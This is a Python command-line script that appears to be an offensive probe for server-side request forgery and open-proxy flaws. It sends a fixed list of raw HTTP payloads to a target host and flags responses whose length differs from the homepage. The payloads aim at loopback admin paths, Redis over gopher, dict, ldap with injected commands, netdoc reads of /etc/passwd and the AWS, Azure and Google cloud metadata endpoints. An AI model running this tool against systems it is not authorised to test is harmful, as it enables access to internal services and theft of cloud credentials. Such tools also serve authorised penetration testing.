#!/usr/bin/env python3
import http.client
import socket
import ssl
import sys
import re
from urllib.parse import urlparse

baseline_length = None


# Colors
RED = "\033[91m"
YELLOW = "\033[93m"
GREEN = "\033[92m"
RESET = "\033[0m"


HIDE_HEADERS = [
    "date",
    "Date",
    "connection",
    "vary",
    "set-cookie",
    "x-frame-options",
    "strict-transport-security",
    "access-control-allow-origin",
    "access-control-allow-credentials",
    "cross-origin-resource-policy",
    "x-xss-protection",
    "origin",
    "expires",
    "pragma",
    "etag",
    "content-security-policy",
    "x-content-type-options",
    "cache-control",
    "alt-svc",
    "accept-ranges",
    "last-modified",
    "x-cache",
    "referrer-policy",
    "permissions-policy"
]


def decode_chunked(body: str) -> str:
    """Decode a chunked transfer-encoding body."""
    decoded = b""
    i = 0
    while i < len(body):
        # Find next CRLF (chunk size line)
        crlf = body.find("\r\n", i)
        if crlf == -1:
            break
        chunk_size_hex = body[i:crlf]
        try:
            chunk_size = int(chunk_size_hex, 16)
        except ValueError:
            break
        if chunk_size == 0:
            break
        i = crlf + 2
        decoded += body[i:i+chunk_size].encode(errors="ignore")
        i += chunk_size + 2  # skip chunk + CRLF
    return decoded.decode(errors="ignore")




def get_baseline_length(url, max_redirects=5, timeout=10):
    """Fetch the site root, follow redirects, return content-length (or computed length)."""
    parsed = urlparse(url)
    scheme = parsed.scheme or "https"
    host = parsed.hostname
    port = parsed.port or (443 if scheme == "https" else 80)

    conn_class = http.client.HTTPSConnection if scheme == "https" else http.client.HTTPConnection
    conn = conn_class(host, port, timeout=timeout)
    path = parsed.path or "/"

    try:
        redirects = 0
        while True:
            conn.request("GET", path, headers={"User-Agent": "Mozilla/5.0"})
            resp = conn.getresponse()

            # follow redirects
            if resp.status in (301, 302, 303, 307, 308) and redirects < max_redirects:
                location = resp.getheader("Location")
                if not location:
                    break
                # resolve relative location
                if "://" not in location:
                    # keep same scheme/host
                    if location.startswith("/"):
                        parsed = urlparse(f"{scheme}://{host}{location}")
                    else:
                        parsed = urlparse(f"{scheme}://{host}/{location}")
                else:
                    parsed = urlparse(location)
                scheme = parsed.scheme or scheme
                host = parsed.hostname or host
                path = parsed.path or "/"
                port = parsed.port or (443 if scheme == "https" else 80)
                conn.close()
                conn_class = http.client.HTTPSConnection if scheme == "https" else http.client.HTTPConnection
                conn = conn_class(host, port, timeout=timeout)
                redirects += 1
                continue

            # got final response
            te = resp.getheader("Transfer-Encoding", "")
            if te.lower() == "chunked":
                # read raw and decode chunked using your decode_chunked()
                raw = resp.read().decode(errors="ignore")
                decoded = decode_chunked(raw)
                return len(decoded.encode("utf-8", errors="ignore"))

            cl = resp.getheader("Content-Length")
            if cl:
                try:
                    return int(cl)
                except Exception:
                    pass

            # fallback: read full body and return its length
            body = resp.read()
            return len(body)

    except Exception as e:
        short_err = str(e).split(":")[1]
        print(f"{RED}-------------------- [!] Failed fetch Default Content-Length: {short_err}{RESET}")
        return None
    finally:
        try:
            conn.close()
        except:
            pass





def filter_response(raw_response: str) -> str:
    headers, _, body = raw_response.partition("\r\n\r\n")

    status_line = headers.split("\r\n")[0]
    if "400 Bad Request" in status_line:
        match = re.search(r"<address>(.*?)</address>", body, re.IGNORECASE | re.DOTALL)
        if match:
            address_info = match.group(1).strip()
            return f"{RED}[!] 400 bad request{RESET}\n{RED}[!] {address_info}{RESET}\n"
        else:
            return f"{RED}[!] 400 bad request{RESET}\n"

    else:
        content_length = None

        if "transfer-encoding: chunked" in headers.lower():
            decoded_body = decode_chunked(body)

            filtered_headers = []
            for line in headers.split("\r\n"):
                if not line:
                    continue
                header_name = line.split(":", 1)[0].strip().lower()
                if header_name in HIDE_HEADERS or header_name == "transfer-encoding":
                    continue
                filtered_headers.append(line)

            content_length = len(decoded_body)
            filtered_headers.append(f"Content-Length: {content_length}")
            result = "\r\n".join(filtered_headers) + "\r\n\r\n"

        else:
            filtered_headers = []
            for line in headers.split("\r\n"):
                if not line:
                    continue
                header_name = line.split(":", 1)[0].strip().lower()
                if header_name in HIDE_HEADERS:
                    continue
                filtered_headers.append(line)

                if header_name == "content-length":
                    try:
                        content_length = int(line.split(":", 1)[1].strip())
                    except ValueError:
                        pass

            if content_length is None:
                content_length = len(body.encode(errors="ignore"))
                filtered_headers.append(f"Content-Length: {content_length}")

            result = "\r\n".join(filtered_headers) + "\r\n\r\n"

        if content_length is not None and baseline_length is not None:
            if content_length != baseline_length:
                print(f"{YELLOW}-------------------- [*] Content-Length differs from homepage "
                      f"(Expected {baseline_length}, Got {content_length}){RESET}")
            else:
                print(f"{GREEN}-------------------- [+] Content-Length matches homepage ({baseline_length}){RESET}")

        return result
    return headers + "\r\n\r\n"



def send_payload(host, port, scheme, payload):
    response_data = b""

    try:
        if scheme == "https":
            ctx = ssl._create_unverified_context()
            ctx.set_alpn_protocols(["http/1.1"])
            s = socket.create_connection((host, port), timeout=8)  # <-- timeout
            tls = ctx.wrap_socket(s, server_hostname=host)

            proto = tls.selected_alpn_protocol()
            if proto == "h2":
                print(f"{RED}-------------------- [!] Server enforces HTTP/2 only. Aborting{RESET}")
                tls.close()
                return ""

            tls.sendall(payload)
            while True:
                try:
                    data = tls.recv(4096)
                    if not data:
                        break
                    response_data += data     
                except (ConnectionResetError, socket.timeout, TimeoutError):
                    print(f"{RED}-------------------- [!] Connection dropped or timed out{RESET}")
                    break
            tls.close()

        else: 
            s = socket.create_connection((host, port), timeout=8)  # <-- timeout
            s.sendall(payload)
            while True:
                try:
                    data = s.recv(4096)
                    if not data:
                        break
                    response_data += data     
                except (ConnectionResetError, socket.timeout, TimeoutError):
                    print(f"{RED}-------------------- [!] Connection dropped or timed out{RESET}")
                    break  
            s.close()

    except (socket.timeout, TimeoutError):
        print(f"{RED}-------------------- [!] Connection attempt timed out{RESET}")
        return ""
    except Exception as e:
        print(f"{RED}-------------------- [!] Error: {e}{RESET}")
        return ""

    if not response_data:
        return ""
    return filter_response(response_data.decode(errors="ignore"))




# --------------------------- Main ---------------------------
if len(sys.argv) < 3 or sys.argv[1] != "-t":
    print(f"Usage: python {sys.argv[0]} -t https://target.com")
    sys.exit(1)

url = sys.argv[2]
parsed = urlparse(url)

scheme = parsed.scheme
host = parsed.hostname
port = parsed.port

if port is None:
    if scheme == "https":
        port = 443
    elif scheme == "http":
        port = 80
    else:
        print("[!] Unknown scheme, use http:// or https://")
        sys.exit(1)

print("\n")
print(f"{YELLOW}---------- [+] Target: {host}, Scheme: {scheme}, Port: {port}{RESET}")

baseline_length = get_baseline_length(url)
if baseline_length is not None:
    print(f"{YELLOW}-------------------- [*] Default Content-Length: {baseline_length}{RESET}\n")
else:
    print(f"{RED}-------------------- [!] Can't determine Default Content-length{RESET}\n")


payloads = [
    f"GET http://127.0.0.1 HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET http://127.0.0.1/admin HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET ssh://root@127.0.0.1:22 HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET gopher://127.0.0.1:6379/_PING HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET dict://127.0.0.1/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET php://127.0.0.1/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET tftp://127.0.0.1/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET jar:http://127.0.0.1!/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET netdoc:///etc/passwd HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET ldap://localhost:1337/%0astats%0aqui HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"CONNECT http://127.0.0.1 HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET http://192.168.1.2/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET http://169.254.169.254/metadata/v1/maintenance HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode(),
    f"GET http://metadata.google.internal/computeMetadata/v1/instance/id HTTP/1.1\r\nHost: {host}\r\nUser-Agent: Mozilla/5.0\r\nAccept-Encoding: gzip, deflate\r\nAccept: */*\r\n\r\n".encode()
]

for payload in payloads:
    preview = payload.decode(errors="ignore").replace("\r", "").replace("\n", " ")
    print(f"{GREEN}--------- {preview[:35]}{RESET}")
    filtered = send_payload(host, port, scheme, payload)
    if filtered:
        print(f"{YELLOW}{filtered}{RESET}\n")
